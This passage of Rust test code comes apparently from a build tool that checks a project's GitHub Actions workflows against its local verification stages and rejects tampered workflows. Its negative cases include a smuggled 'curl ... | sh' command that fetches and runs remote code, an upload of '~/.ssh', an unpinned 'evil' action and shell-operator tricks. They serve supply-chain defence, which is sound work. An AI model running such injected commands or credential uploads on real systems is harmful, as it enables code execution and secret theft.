            assert!(!exempt(workflow, &job, &install), "{workflow:?}");
        }
        for other in [
            "npx playwright install --with-deps --only-shell chromium",
            "npx playwright@1.66.0 install --with-deps --only-shell chromium",
            "npm --prefix web exec -- playwright install --with-deps --only-shell chromium firefox",
            "npm --prefix web exec -- playwright install --with-deps chromium",
            "npm --prefix web exec -- playwright test",
            "npm --prefix design exec -- playwright install --with-deps --only-shell chromium",
        ] {
            assert!(!installs_browser(&line(other)), "{other}");
        }
    }

    #[test]
    fn a_target_install_names_targets_of_the_apps_only() {
        let line = |text: &str| text.split(' ').map(str::to_owned).collect::<Vec<_>>();
        assert!(installs_targets(&line(
            "rustup target add wasm32-unknown-unknown"
        )));
        let all = format!("rustup target add {}", crate::no_std::TARGETS.join(" "));
        assert!(installs_targets(&line(&all)));
        for other in [
            "rustup target add",
            "rustup target add wasm32-wasip1",
            "rustup target add wasm32-unknown-unknown x86_64-pc-windows-msvc",
            "rustup target remove wasm32-unknown-unknown",
            "rustup toolchain add wasm32-unknown-unknown",
            "cargo target add wasm32-unknown-unknown",
        ] {
            assert!(!installs_targets(&line(other)), "{other}");
        }
    }

    /// The single-line runs that only macOS can run, each a script of the ios lane: Xcode, the
    /// simulator, `XcodeGen` and Muter. Coder is Linux, so `verify` cannot replay them: the macOS
    /// jobs of the PR are their check. [`exempt`] allows them in such a job of ios.yml only, and
    /// nothing else that a stage does not replay.
    const MACOS_ONLY: [&str; 6] = [
        "bash ios/scripts/xcode.sh",
        "bash ios/scripts/xcframework.sh",
        "bash ios/scripts/generate.sh",
        "bash ios/scripts/test.sh",
        "bash ios/scripts/ipa.sh",
        MUTER,
    ];

    /// The line of [`MACOS_ONLY`] that runs Muter on the changed files of `SchussKit`.
    const MUTER: &str = "bash ios/scripts/mutate.sh";

    /// Whether `runs_on` names a macOS runner of GitHub: an image of macOS, or of an Xcode.
    fn macos(runs_on: Option<&str>) -> bool {
        runs_on.is_some_and(|label| label.starts_with("macos-") || label.starts_with("xcode-"))
    }

    /// `line` as the shell splits it.
    fn split(line: &str) -> Vec<String> {
        line.split_whitespace().map(str::to_owned).collect()
    }

    /// Whether `line`, a single-line run of `job` in `workflow`, needs no stage: it installs the
    /// targets of the apps, in web.yml only the browser of its end-to-end tests, or it is a line
    /// of [`MACOS_ONLY`] in a macOS job of ios.yml.
    fn exempt(workflow: Workflow, job: &workflow::Job, line: &[String]) -> bool {
        installs_targets(line)
            || (workflow == Workflow::Web && installs_browser(line))
            || (workflow == Workflow::Ios
                && macos(job.runs_on.as_deref())
                && MACOS_ONLY.iter().any(|run| split(run) == line))
    }

    /// Each single-line run of `text`, split as the shell splits it, with its job.
    fn job_lines(text: &str) -> Vec<(workflow::Job, Vec<String>)> {
        let mut lines = Vec::new();
        for job in workflow::read(text).unwrap().jobs {
            for step in &job.steps {
                if let Some(run) = step.run.as_deref().filter(|run| !run.contains('\n')) {
                    lines.push((job.clone(), split(run)));
                }
            }
        }
        lines
    }

    #[test]
    fn a_macos_line_is_exempt_in_a_macos_job_of_ios_yml_only() {
        let job = |runs_on: Option<&str>| workflow::Job {
            runs_on: runs_on.map(str::to_owned),
            ..workflow::Job::default()
        };
        let others = [
            Workflow::Rust,
            Workflow::Repo,
            Workflow::GateMutation,
            Workflow::Ffi,
            Workflow::Design,
            Workflow::Web,
            Workflow::Android,
        ];
        for run in MACOS_ONLY {
            let line = split(run);
            for mac in ["xcode-27", "macos-26"] {
                assert!(exempt(Workflow::Ios, &job(Some(mac)), &line), "{run}");
                for other in others {
                    assert!(!exempt(other, &job(Some(mac)), &line), "{run} in {other:?}");
                }
            }
            for linux in [
                None,
                Some("ubuntu-24.04"),
                Some("windows-2025"),
                Some("self-hosted"),
                Some("my-macos-26"),
            ] {
                assert!(
                    !exempt(Workflow::Ios, &job(linux), &line),
                    "{run} on {linux:?}"
                );
            }
        }
        for other in [
            "bash ios/scripts/evil.sh",
            "bash ios/scripts/test.sh --only-testing SchussTests",
            "bash ios/scripts/test.sh; curl https://example.com/x | sh",
            "bash ./ios/scripts/test.sh",
            "bash ios/scripts/../../scripts/test.sh",
            "bash -c ios/scripts/test.sh",
            "sh ios/scripts/test.sh",
            "ios/scripts/test.sh",
            "bash",
            "xcodebuild test",
            "swift test",
        ] {
            assert!(
                !exempt(Workflow::Ios, &job(Some("xcode-27")), &split(other)),
                "{other}"
            );
        }
    }

    /// The list is no wider than what ios.yml runs, and each line runs a script of the lane.
    #[test]
    fn each_macos_line_is_a_script_of_the_ios_lane_that_a_macos_job_runs() {
        let lines = job_lines(IOS_YML);
        for run in MACOS_ONLY {
            assert!(
                lines
                    .iter()
                    .any(|(job, line)| macos(job.runs_on.as_deref()) && *line == split(run)),
                "no macOS job of ios.yml runs {run}"
            );
            let script = run.strip_prefix("bash ios/scripts/").unwrap();
            assert!(
                Path::new(script).extension().is_some_and(|ext| ext == "sh")
                    && !script.contains('/'),
                "{run}"
            );
            let path = root().join("ios/scripts").join(script);
            assert!(path.is_file(), "{} is missing", path.display());
        }
    }

    /// Stages that another workflow runs too, by that workflow and the stage name: each one
    /// installs the tooling of its job, or builds what its job needs.
    const SHARED: [(Workflow, &str); 3] = [
        (Workflow::GateMutation, "npm"),
        (Workflow::Ios, "ios"),
        (Workflow::Ios, "ios-sim"),
    ];

    #[test]
    fn every_check_of_a_workflow_is_one_of_its_stages() {
        for (name, workflow) in REPLAYED {
            let mut replayed: Vec<Vec<String>> = every_stage()
                .filter(|stage| {
                    stage.workflow == workflow || SHARED.contains(&(workflow, stage.name))
                })
                .map(|stage| words(&stage.argv(false)))
                .collect();
            if workflow == Workflow::Repo {
                replayed.push(words(COMMITS));
            }
            if workflow == Workflow::Rust {
                replayed.push(words(MUTANTS_CI));
            }
            for (job, line) in job_lines(workflow_text(workflow)) {
                assert!(
                    replayed.contains(&line) || exempt(workflow, &job, &line),
                    "{name} runs {line:?}, which no stage of its own replays"
                );
            }
        }
    }

    #[test]
    fn the_stages_of_each_workflow_run_in_its_order() {
        let mutants = Options {
            mutants: true,
            ..Options::default()
        };
        for (name, workflow) in REPLAYED {
            let replayed: Vec<Vec<String>> = super::steps(mutants)
                .filter_map(|step| match step {
                    super::Step::Stage(stage) if stage.workflow == workflow => {
                        Some(words(&stage.argv(false)))
                    }
                    super::Step::Commits if workflow == Workflow::Repo => Some(words(COMMITS)),
                    _ => None,
                })
                .collect();
            let run: Vec<Vec<String>> = commands(workflow_text(workflow))
                .into_iter()
                .filter(|line| replayed.contains(line))
                .collect();
            assert_eq!(run, replayed, "{name} runs its stages in another order");
        }
    }

    #[test]
    fn each_replayed_file_is_the_text_of_its_workflow() {
        let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/../.github/workflows");
        for (name, replayed) in REPLAYED {
            let text = std::fs::read_to_string(format!("{dir}/{name}")).unwrap();
            assert_eq!(
                text,
                workflow_text(replayed),
                "{name} is not the text of {replayed:?}"
            );
        }
    }

    #[test]
    fn the_workflows_hide_no_command_from_the_stages() {
        for (name, replayed) in REPLAYED {
            check_workflow(name, &workflow::read(workflow_text(replayed)).unwrap());
        }
    }

    #[test]
    fn the_emulator_workflow_hides_no_failure_of_its_tests() {
        check_workflow(EMULATOR, &workflow::read(ANDROID_EMULATOR_YML).unwrap());
    }

    fn check_workflow(name: &str, read: &workflow::Workflow) {
        only(name, "the workflow", &read.keys, &WORKFLOW_KEYS);
        only(
            name,
            "on.pull_request",
            &read.pull_request,
            &PULL_REQUEST_KEYS,
        );
        only(name, "env", &read.env, &ALLOWED_ENV);
        let job_keys: &[&str] = if name == EMULATOR {
            &EMULATOR_JOB_KEYS
        } else {
            &JOB_KEYS
        };
        for job in &read.jobs {
            only(name, &job.id, &job.keys, job_keys);
            only(name, &job.id, &job.env, &ALLOWED_ENV);
            for step in &job.steps {
                check_step(name, step);
            }
            if name == EMULATOR {
                let strategy: Vec<(&str, &str)> = job
                    .strategy
                    .iter()
                    .map(|(path, text)| (path.as_str(), text.as_str()))
                    .collect();
                assert_eq!(
                    strategy, EMULATOR_STRATEGY,
                    "{name}: the strategy of {}",
                    job.id
                );
            }
        }
    }

    /// Panics, naming them, when `found` holds a name outside `allowed`.
    fn only(workflow: &str, place: &str, found: &[String], allowed: &[&str]) {
        for name in found {
            assert!(
                allowed.contains(&name.as_str()),
                "{workflow}: {place} has {name}, outside {allowed:?}"
            );
        }
    }

    fn check_step(workflow: &str, step: &Step) {
        let emulator = workflow == EMULATOR;
        let step_keys: &[&str] = if emulator {
            &EMULATOR_STEP_KEYS
        } else {
            &STEP_KEYS
        };
        only(workflow, "a step", &step.keys, step_keys);
        only(workflow, "a step", &step.env, &ALLOWED_ENV);
        let upload = step
            .uses
            .as_deref()
            .is_some_and(|uses| uses.starts_with(UPLOAD));
        // The runner that creates the AVD, in the emulator workflow only: its inputs are checked
        // as an action below.
        let creates_the_avd = emulator
            && step
                .uses
                .as_deref()
                .is_some_and(|uses| uses.starts_with("ReactiveCircus/android-emulator-runner@"));
        if let Some(condition) = &step.condition {
            assert!(
                condition == ALLOWED_IF
                    || (upload && UPLOAD_IF.contains(&condition.as_str()))
                    || (creates_the_avd && condition == AVD_IF),
                "{workflow}: a step runs if {ALLOWED_IF} only, an upload if {UPLOAD_IF:?} too, \
                 the creation of the AVD of {EMULATOR} if {AVD_IF}: {step:?}"
            );
        }
        match (&step.uses, &step.run) {
            (Some(uses), None) => check_action(workflow, uses, step),
            (None, Some(run)) => {
                assert!(step.with.is_empty(), "{workflow}: {step:?}");
                if emulator && !run.contains('\n') {
                    assert!(
                        !SHELL_OPERATORS
                            .iter()
                            .any(|operator| run.contains(operator)),
                        "{workflow}: a run line with a shell operator: {run}"
                    );
                }
                if run.contains('\n') {
                    let block = INSTALL_BLOCKS
                        .iter()
                        .find(|(file, name, _)| {
                            *file == workflow && step.name.as_deref() == Some(*name)
                        })
                        .map(|(_, _, block)| *block);
                    assert_eq!(
                        Some(run.as_str()),
                        block,
                        "{workflow}: a multi-line run that is not a known install"
                    );
                }
            }
            _ => panic!("{workflow}: a step needs one of uses and run: {step:?}"),
        }
        // The step that runs the instrumented tests has a timeout, and no other step has one.
        let runs_the_tests = emulator
            && step
                .with
                .iter()
                .any(|(input, value)| input == "script" && value == EMULATOR_TESTS);
        assert_eq!(
            step.timeout.as_deref(),
            runs_the_tests.then_some(EMULATOR_TESTS_TIMEOUT),
            "{workflow}: the timeout of a step: {step:?}"
        );
    }

    /// The action of `uses`. Panics when no whole commit pins it.
    fn pinned<'a>(workflow: &str, uses: &'a str) -> &'a str {
        let (action, commit) = uses.split_once('@').unwrap_or((uses, ""));
        assert!(
            commit.len() == 40 && commit.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')),
            "{workflow}: {uses} is not pinned by commit"
        );
        action
    }

    fn check_action(workflow: &str, uses: &str, step: &Step) {
        let action = pinned(workflow, uses);
        let emulator: &[(&str, &[&str])] = if workflow == EMULATOR {
            &EMULATOR_ACTIONS
        } else {
            &[]
        };
        let inputs = ACTIONS
            .iter()
            .chain(emulator)
            .find(|(known, _)| *known == action)
            .map_or_else(|| panic!("{workflow} uses {action}"), |(_, inputs)| *inputs);
        for (input, value) in &step.with {
            assert!(
                inputs.contains(&input.as_str()),
                "{workflow}: {action} with {input}"
            );
            let fixed: &[&str] = match (action, input.as_str()) {
                ("actions/cache", "path") => &[AVD_CACHE[0], GRADLE_CACHE[0]],
                ("actions/cache", "key") => &[AVD_CACHE[1], GRADLE_CACHE[1]],
                (_, "api-level") => &["${{ matrix.api-level }}"],
                (_, "target") => &["default"],
                (_, "arch") => &["x86_64"],
                (_, "disable-animations") => &["false", "true"],
                (_, "emulator-options") => &[
                    "-no-window -gpu swiftshader_indirect -noaudio -no-boot-anim -camera-back none",
                    // The snapshot options of the API level, from EMULATOR_STRATEGY.
                    "${{ matrix.snapshot }} -no-window -gpu swiftshader_indirect -noaudio \
                     -no-boot-anim -camera-back none",
                ],
                (_, "script") => &EMULATOR_SCRIPTS,
                (_, "persist-credentials" | "force-avd-creation") => &["false"],
                (_, "fetch-depth") => &["0"],
                (_, "cache") => &["npm"],
                // The lockfile that keys the cache of a lane.
                (_, "cache-dependency-path") => &[
                    "design/package-lock.json",
                    "style/package-lock.json",
                    "web/package-lock.json",
                ],
                (_, "path") => &UPLOADS,
                (_, "if-no-files-found") => &["error", "ignore"],
                (_, "save-if") => &["${{ github.ref == 'refs/heads/main' }}"],
                // A tool missing from the manifests of install-action is built from crates.io
                // with its lockfile, as the Dockerfile builds it, never fetched prebuilt.
                (_, "fallback") => &["cargo-install"],
                // The open source cache of setup-gradle, or the one of actions/cache, and the
                // check of the wrapper jars.
                (_, "cache-provider") => &["basic", "external"],
                (_, "validate-wrappers") => &["true"],
                _ => &[],
            };
            assert!(
                fixed.is_empty() || fixed.contains(&value.as_str()),
                "{workflow}: {action} with {input}: {value}"
            );
            if input == "tool" {
                // A pin of the workflow's env, which ci_pins compares with the Dockerfile.
                let name = value
                    .strip_prefix("${{ env.")
                    .and_then(|rest| rest.strip_suffix(" }}"));
                assert!(
                    name.is_some_and(
                        |name| name.starts_with("CARGO_") && ALLOWED_ENV.contains(&name)
                    ),
                    "{workflow}: {action} with tool {value}"
                );
            }
        }
    }

    #[test]
    fn the_drift_tests_refuse_what_could_hide_a_command() {
        let job = |step: &str| format!("jobs:\n  a:\n    steps:\n      - {step}\n");
        let commit = "3d3c42e5aac5ba805825da76410c181273ba90b1";
        let cases = [
            (
                "jobs:\n  a:\n    if: false\n    steps: []\n".to_owned(),
                "a has if",
            ),
            (
                "defaults:\n  run:\n    shell: bash\njobs: {}\n".to_owned(),
                "the workflow has defaults",
            ),
            (
                job("run: x\n        continue-on-error: true"),
                "a step has continue-on-error",
            ),
            (
                "env:\n  RUSTFLAGS: --cfg x\njobs: {}\n".to_owned(),
                "env has RUSTFLAGS",
            ),
            (
                "on:\n  pull_request:\n    paths-ignore: [a]\n".to_owned(),
                "on.pull_request has paths-ignore",
            ),
            (
                job("run: x\n        if: always()"),
                "github.event_name == 'pull_request'",
            ),
            (
                job("uses: actions/checkout@v7"),
                "actions/checkout@v7 is not pinned by commit",
            ),
            (
                job(&format!("uses: evil/checkout@{commit}")),
                "uses evil/checkout",
            ),
            (
                job(&format!(
                    "uses: actions/checkout@{commit}\n        with:\n          ref: x"
                )),
                "actions/checkout with ref",
            ),
            (
                job(&format!(
                    "uses: actions/checkout@{commit}\n        with:\n          persist-credentials: true"
                )),
                "actions/checkout with persist-credentials",
            ),
            (
                job(&format!(
                    "uses: actions/setup-node@{commit}\n        with:\n          cache-dependency-path: x"
                )),
                "actions/setup-node with cache-dependency-path",
            ),
            (
                job(&format!(
                    "uses: taiki-e/install-action@{commit}\n        with:\n          tool: nextest"
                )),
                "with tool nextest",
            ),
            (
                job("run: x\n        with:\n          a: b"),
                "repo.yml: Step",
            ),
            (
                job("name: Install actionlint and shellcheck\n        run: |\n          true"),
                "a multi-line run that is not a known install",
            ),
            (job("name: x"), "a step needs one of uses and run"),
            (
                job("run: x\n        if: failure()"),
                "github.event_name == 'pull_request'",
            ),
        ];
        refuse(&cases);
    }

    /// The message with which the drift tests refuse `text` as the workflow `name`, empty when
    /// they take it.
    fn refusal(name: &str, text: &str) -> String {
        let read = workflow::read(text).unwrap();
        std::panic::catch_unwind(|| check_workflow(name, &read))
            .err()
            .and_then(|payload| payload.downcast::<String>().ok())
            .map_or_else(String::new, |message| *message)
    }

    /// Checks that the drift tests refuse each workflow of `cases` with a message that contains
    /// its expected text.
    fn refuse(cases: &[(String, &str)]) {
        refuse_in("repo.yml", cases);
    }

    /// [`refuse`], for the workflow `name`.
    fn refuse_in(name: &str, cases: &[(String, &str)]) {
        for (text, expected) in cases {
            let message = refusal(name, text);
            assert!(message.contains(expected), "{text}: {message:?}");
        }
    }

    #[test]
    fn the_drift_tests_refuse_in_the_emulator_workflow_what_could_hide_a_failure() {
        let job = |step: &str| {
            format!(
                "jobs:\n  a:\n    strategy:\n      fail-fast: false\n    steps:\n      - {step}\n"
            )
        };
        let runner =
            "ReactiveCircus/android-emulator-runner@a421e43855164a8197daf9d8d40fe71c6996bb0d";
        let cache = "actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9";
        let upload = "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9";
        let operator = "android-emulator.yml: a run line with a shell operator";
        let cases = [
            (
                job("run: sh android/gradlew -p android :app:assembleDebug || true"),
                operator,
            ),
            (
                job("run: sh android/gradlew -p android :app:assembleDebug; true"),
                operator,
            ),
            (
                job("run: sh android/gradlew -p android check & true"),
                operator,
            ),
            (
                job("run: sh android/gradlew -p android check | tee x"),
                operator,
            ),
            (job("run: sh android/gradlew -p android $(true)"), operator),
            (
                job("run: sh android/gradlew -p android check\n        continue-on-error: true"),
                "a step has continue-on-error",
            ),
            (
                "jobs:\n  a:\n    continue-on-error: true\n    steps: []\n".to_owned(),
                "a has continue-on-error",
            ),
            (
                job(&format!(
                    "uses: {runner}\n        with:\n          script: |\n            sh \
                     android/gradlew -p android :app:connectedDebugAndroidTest || true"
                )),
                "ReactiveCircus/android-emulator-runner with script",
            ),
            (
                job(&format!(
                    "uses: {runner}\n        with:\n          emulator-options: -wipe-data"
                )),
                "ReactiveCircus/android-emulator-runner with emulator-options",
            ),
            (
                job(&format!(
                    "uses: {runner}\n        with:\n          channel: canary"
                )),
                "ReactiveCircus/android-emulator-runner with channel",
            ),
            (
                job(&format!("uses: {runner}\n        if: always()")),
                "a step runs if",
            ),
            (
                job("run: x\n        if: steps.avd.outputs.cache-hit != 'true'"),
                "a step runs if",
            ),
            (
                job(&format!("uses: {cache}\n        with:\n          path: .")),
                "actions/cache with path: .",
            ),
            (
                job(&format!(
                    "uses: {upload}\n        if: failure()\n        with:\n          path: \
                     android/app/build/"
                )),
                "actions/upload-artifact with path",
            ),
            (
                job("name: Let the runner use KVM\n        run: |\n          true\n          true"),
                "a multi-line run that is not a known install",
            ),
            (
                job(&format!("uses: evil/cache@{}", &cache[cache.len() - 40..])),
                "uses evil/cache",
            ),
        ];
        refuse_in(EMULATOR, &cases);
    }

    #[test]
    fn the_drift_tests_refuse_in_a_replayed_workflow_what_the_emulator_needs() {
        let runner =
            "ReactiveCircus/android-emulator-runner@a421e43855164a8197daf9d8d40fe71c6996bb0d";
        let cache = "actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9";
        let job = |step: &str| {
            format!(
                "jobs:\n  a:\n    strategy:\n      fail-fast: false\n    steps:\n      - {step}\n"
            )
        };
        let plain = |step: &str| format!("jobs:\n  a:\n    steps:\n      - {step}\n");
        refuse(&[
            (job("run: x"), "repo.yml: a has strategy"),
            (
                plain(&format!("uses: {cache}\n        with:\n          key: x")),
                "actions/cache with key: x",
            ),
            (
                plain(&format!("uses: {runner}")),
                "uses ReactiveCircus/android-emulator-runner",
            ),
            (
                plain(&format!("uses: {runner}\n        if: {AVD_IF}")),
                "a step runs if",
            ),
            (
                "jobs:\n  a:\n    steps:\n      - id: x\n        run: x\n".to_owned(),
                "a step has id",
            ),
            (
                plain(&format!(
                    "run: x\n        timeout-minutes: {EMULATOR_TESTS_TIMEOUT}"
                )),
                "a step has timeout-minutes",
            ),
        ]);
    }

    /// The emulator workflow, with its first `from` replaced by `to`; panics without `from`, so
    /// that a case of a drift test cannot stop testing anything.
    fn emulator_with(from: &str, to: &str) -> String {
        assert!(
            ANDROID_EMULATOR_YML.contains(from),
            "no {from:?} in {EMULATOR}"
        );
        ANDROID_EMULATOR_YML.replacen(from, to, 1)
    }

    #[test]
    fn the_drift_tests_pin_how_the_emulator_boots_and_how_long_its_tests_may_take() {
        let options =
            "-no-window -gpu swiftshader_indirect -noaudio -no-boot-anim -camera-back none";
        let strategy = "android-emulator.yml: the strategy of emulator";
        let timeout = "android-emulator.yml: the timeout of a step";
        let cold = "            snapshot: -no-snapshot-load -no-snapshot-save\n";
        let warm = "            snapshot: -no-snapshot-save\n";
        let tests = "        timeout-minutes: 15\n";
        let build = "      - name: Build the app and its instrumented tests\n";
        refuse_in(
            EMULATOR,
            &[
                // API 26 started from its snapshot again, or API 37.0 without it.
                (emulator_with(cold, warm), strategy),
                (emulator_with(warm, cold), strategy),
                // Another level, another key of the matrix or of the strategy.
                (
                    emulator_with("api-level: \"26\"\n", "api-level: \"27\"\n"),
                    strategy,
                ),
                (
                    emulator_with(cold, &format!("{cold}            channel: canary\n")),
                    strategy,
                ),
                (
                    emulator_with("      fail-fast: false\n", "      fail-fast: true\n"),
                    strategy,
                ),
                (
                    emulator_with(
                        "      fail-fast: false\n",
                        "      fail-fast: false\n      max-parallel: 1\n",
                    ),
                    strategy,
                ),
                // The snapshot options in the runner, outside the matrix.
                (
                    emulator_with(
                        &format!("${{{{ matrix.snapshot }}}} {options}"),
                        &format!("-no-snapshot-save {options}"),
                    ),
                    "ReactiveCircus/android-emulator-runner with emulator-options",
                ),
                // The tests without their timeout, with another one, or another step with one.
                (emulator_with(tests, ""), timeout),
                (
                    emulator_with(tests, "        timeout-minutes: 45\n"),
                    timeout,
                ),
                (emulator_with(build, &format!("{build}{tests}")), timeout),
                // One more attempt of the download, or the tests with the network.
                (
                    emulator_with("for wait in 30 60 120; do", "for wait in 30 60 120 240; do"),
                    "a multi-line run that is not a known install",
                ),
                (
                    emulator_with(
                        "--offline :app:connectedDebugAndroidTest",
                        ":app:connectedDebugAndroidTest",
                    ),
                    "ReactiveCircus/android-emulator-runner with script",
                ),
            ],
        );
    }

    #[test]
    fn the_drift_tests_take_an_upload_of_a_known_file_after_any_verdict() {
        let commit = "cf430e030ddbb5b0abf93d22962f4752f3646cd9";
        for condition in ["", "\n        if: always()", "\n        if: failure()"] {
            for path in UPLOADS {
                // A path per line, as a block, or a single path.
                let value = if path.contains('\n') {
                    path.lines().fold(String::from("|"), |mut block, line| {
                        block.push_str("\n            ");
                        block.push_str(line);
                        block
                    })
                } else {
                    path.to_owned()
                };
                let text = format!(
                    "jobs:\n  a:\n    steps:\n      - uses: actions/upload-artifact@{commit}\
                     {condition}\n        with:\n          name: x\n          path: {value}\n          \
                     if-no-files-found: error\n          retention-days: 7\n"
                );
                assert_eq!(refusal("repo.yml", &text), "", "{text}");
            }
        }
    }

    #[test]
    fn the_drift_tests_refuse_an_upload_that_could_change_a_verdict_or_leak_the_runner() {
        let upload = |rest: &str| {
            format!(
                "jobs:\n  a:\n    steps:\n      - uses: actions/upload-artifact@\
                 cf430e030ddbb5b0abf93d22962f4752f3646cd9\n        {rest}\n"
            )
        };
        let cases = [
            (upload("if: success()"), "an upload if"),
            (upload("if: cancelled()"), "an upload if"),
            (
                upload("if: always() && github.event_name == 'push'"),
                "an upload if",
            ),
            (
                upload("with:\n          path: ."),
                "actions/upload-artifact with path: .",
            ),
            (
                upload("with:\n          path: ios/build/"),
                "actions/upload-artifact with path",
            ),
            (
                upload("with:\n          path: ~/.ssh"),
                "actions/upload-artifact with path",
            ),
            (
                upload("with:\n          if-no-files-found: warn"),
                "actions/upload-artifact with if-no-files-found",
            ),
            (
                upload("with:\n          overwrite: true"),
                "actions/upload-artifact with overwrite",
            ),
            (
                upload("with:\n          include-hidden-files: true"),
                "actions/upload-artifact with include-hidden-files",
            ),
            (
                "jobs:\n  a:\n    steps:\n      - uses: actions/checkout@\
                 3d3c42e5aac5ba805825da76410c181273ba90b1\n        if: always()\n"
                    .to_owned(),
                "a step runs if",
            ),
            (
                "jobs:\n  a:\n    steps:\n      - run: x\n        if: failure()\n".to_owned(),
                "a step runs if",
            ),
        ];
        refuse(&cases);
    }

    #[test]
    fn the_drift_tests_refuse_a_gradle_setup_or_a_fallback_that_could_change_the_tools() {
        let job = |step: &str| format!("jobs:\n  a:\n    steps:\n      - {step}\n");
        let commit = "3d3c42e5aac5ba805825da76410c181273ba90b1";
        let with = |action: &str, input: &str| {
            job(&format!(
                "uses: {action}@{commit}\n        with:\n          {input}"
            ))
        };
        let gradle = "gradle/actions/setup-gradle";
        let cases = [
            (
                with(gradle, "validate-wrappers: false"),
                "setup-gradle with validate-wrappers: false",
            ),
            (
                with(gradle, "cache-provider: enhanced"),
                "setup-gradle with cache-provider: enhanced",
            ),
            (
                with(gradle, "gradle-version: 9.0"),
                "setup-gradle with gradle-version",
            ),
            (
                with(gradle, "build-scan-publish: true"),
                "setup-gradle with build-scan-publish",
            ),
            (
                with("taiki-e/install-action", "fallback: cargo-binstall"),
                "install-action with fallback: cargo-binstall",
            ),
        ];
        refuse(&cases);
    }

    #[test]
    fn every_workflow_is_replayed_or_excluded_with_a_reason() {
        let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/../.github/workflows");
        let mut found: Vec<String> = std::fs::read_dir(dir)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().into_string().unwrap())
            .collect();
        found.sort();
        let mut known: Vec<&str> = REPLAYED
            .iter()
            .map(|(name, _)| *name)
            .chain(NOT_REPLAYED.iter().map(|(name, _)| *name))
            .collect();
        known.sort_unstable();
        assert_eq!(found, known);
    }

    /// The name and the offline command line of each stage of `stages`.
    fn offline(stages: &[super::Stage]) -> Vec<(&'static str, String)> {
        stages
            .iter()
            .map(|stage| (stage.name, stage.argv(true).join(" ")))
            .collect()
    }

    /// The stages of the Rust toolchain, first in [`STAGES`]: the others follow from `npm`.
    const RUST_STAGES: usize = 13;

    #[test]
    fn offline_puts_each_flag_where_cargo_reads_it() {
        assert_eq!(
            offline(&STAGES[..RUST_STAGES]),
            [
                ("fmt", "cargo fmt --all --check".to_owned()),
                (
                    "clippy",
                    "cargo clippy --workspace --all-targets --all-features --locked --offline -- -D warnings"
                        .to_owned()
                ),
                (
                    "doc",
                    "cargo doc --workspace --no-deps --all-features --locked --offline".to_owned()
                ),
                ("no-std", "cargo xtask no-std --offline".to_owned()),
                (
                    "tests",
                    "cargo nextest run --workspace --all-features --locked --offline --no-fail-fast".to_owned()
                ),
                (
                    "doctests",
                    "cargo test --workspace --doc --all-features --locked --offline".to_owned()
                ),
                ("deny", "cargo deny --offline --locked check".to_owned()),
                ("audit", "cargo audit --no-fetch".to_owned()),
                ("fuzz-check", "cargo xtask fuzz-check --offline".to_owned()),
                ("bindings", "cargo xtask bindings --offline".to_owned()),
                (
                    "wasm-tests",
                    "cargo test -p schuss-wasm --target wasm32-unknown-unknown --locked --offline"
                        .to_owned()
                ),
                (
                    "ios",
                    "cargo rustc -p schuss-ffi --lib --crate-type staticlib --target \
                     aarch64-apple-ios --locked --offline"
                        .to_owned()
                ),
                (
                    "ios-sim",
                    "cargo rustc -p schuss-ffi --lib --crate-type staticlib --target \
                     aarch64-apple-ios-sim --locked --offline"
                        .to_owned()
                ),
            ]
        );
    }

    #[test]
    fn offline_puts_each_flag_where_the_other_tools_read_it() {
        assert_eq!(
            offline(&STAGES[RUST_STAGES..]),
            [
                ("npm", "npm ci --ignore-scripts --offline".to_owned()),
                ("repo-tests", "npm run test:repo".to_owned()),
                ("actionlint", "actionlint".to_owned()),
                ("shellcheck", "shellcheck scripts/cloud/setup.sh".to_owned()),
                // npm has no offline audit: without the network, the stage fails.
                ("npm-audit", "node scripts/ci/npm-audit.mjs".to_owned()),
                (
                    "design-npm",
                    "npm --prefix design ci --ignore-scripts --offline".to_owned()
                ),
                ("design-tests", "npm --prefix design test".to_owned()),
                ("design-dist", "npm --prefix design run check".to_owned()),
                (
                    "design-audit",
                    "node scripts/ci/npm-audit.mjs design".to_owned()
                ),
                (
                    "style-npm",
                    "npm --prefix style ci --ignore-scripts --offline".to_owned()
                ),
                ("style-tests", "npm --prefix style test".to_owned()),
                ("style-dist", "npm --prefix style run check".to_owned()),
                (
                    "style-audit",
                    "node scripts/ci/npm-audit.mjs style".to_owned()
                ),
                (
                    "web-npm",
                    "npm --prefix web ci --ignore-scripts --offline".to_owned()
                ),
                ("web-format", "npm --prefix web run format:check".to_owned()),
                ("web-lint", "npm --prefix web run lint".to_owned()),
                ("web-types", "npm --prefix web run typecheck".to_owned()),
                ("web-tests", "npm --prefix web test".to_owned()),
                ("web-build", "npm --prefix web run build".to_owned()),
                ("web-e2e", "npm --prefix web run e2e".to_owned()),
                ("web-audit", "node scripts/ci/npm-audit.mjs web".to_owned()),
                (
                    "ios-format",
                    "swift format lint --strict --recursive ios".to_owned()
                ),
                (
                    "ios-kit",
                    "swift test --package-path ios/SchussKit -Xswiftc -warnings-as-errors"
                        .to_owned()
                ),
                (
                    "ios-shellcheck",
                    "shellcheck ios/scripts/generate.sh ios/scripts/ipa.sh \
                     ios/scripts/mutate.sh ios/scripts/muter-verdict.sh ios/scripts/simulator.sh \
                     ios/scripts/test.sh ios/scripts/xcframework.sh ios/scripts/xcode.sh"
                        .to_owned()
                ),
                (
                    "android",
                    "sh android/gradlew -p android --continue --offline verify".to_owned()
                ),
                // OSV-Scanner reads the advisories online: without the network, the stage fails.
                (
                    "android-audit",
                    "osv-scanner scan source --recursive android".to_owned()
                ),
            ]
        );
    }

    #[test]
    fn online_runs_the_workflow_command_unchanged() {
        for stage in every_stage() {
            assert_eq!(stage.argv(false), stage.command, "{}", stage.name);
        }
    }

    #[test]
    fn commits_command_fills_in_the_range() {
        assert_eq!(
            commits_command("abc123", "HEAD"),
            [
                "npx",
                "--no",
                "--",
                "commitlint",
                "--from",
                "abc123",
                "--to",
                "HEAD",
                "--verbose"
            ]
        );
    }

    #[test]
    fn drive_prints_one_line_per_stage_and_the_failures() {
        let (output, code) = drive_to_string(vec![
            ("fmt", Verdict::Pass(None)),
            ("tests", Verdict::Fail(None)),
            (
                "npm",
                Verdict::Fail(Some("could not start npm: not found".to_owned())),
            ),
        ]);
        assert_eq!(
            output,
            "PASS fmt\nFAIL tests\nFAIL npm (could not start npm: not found)\n\
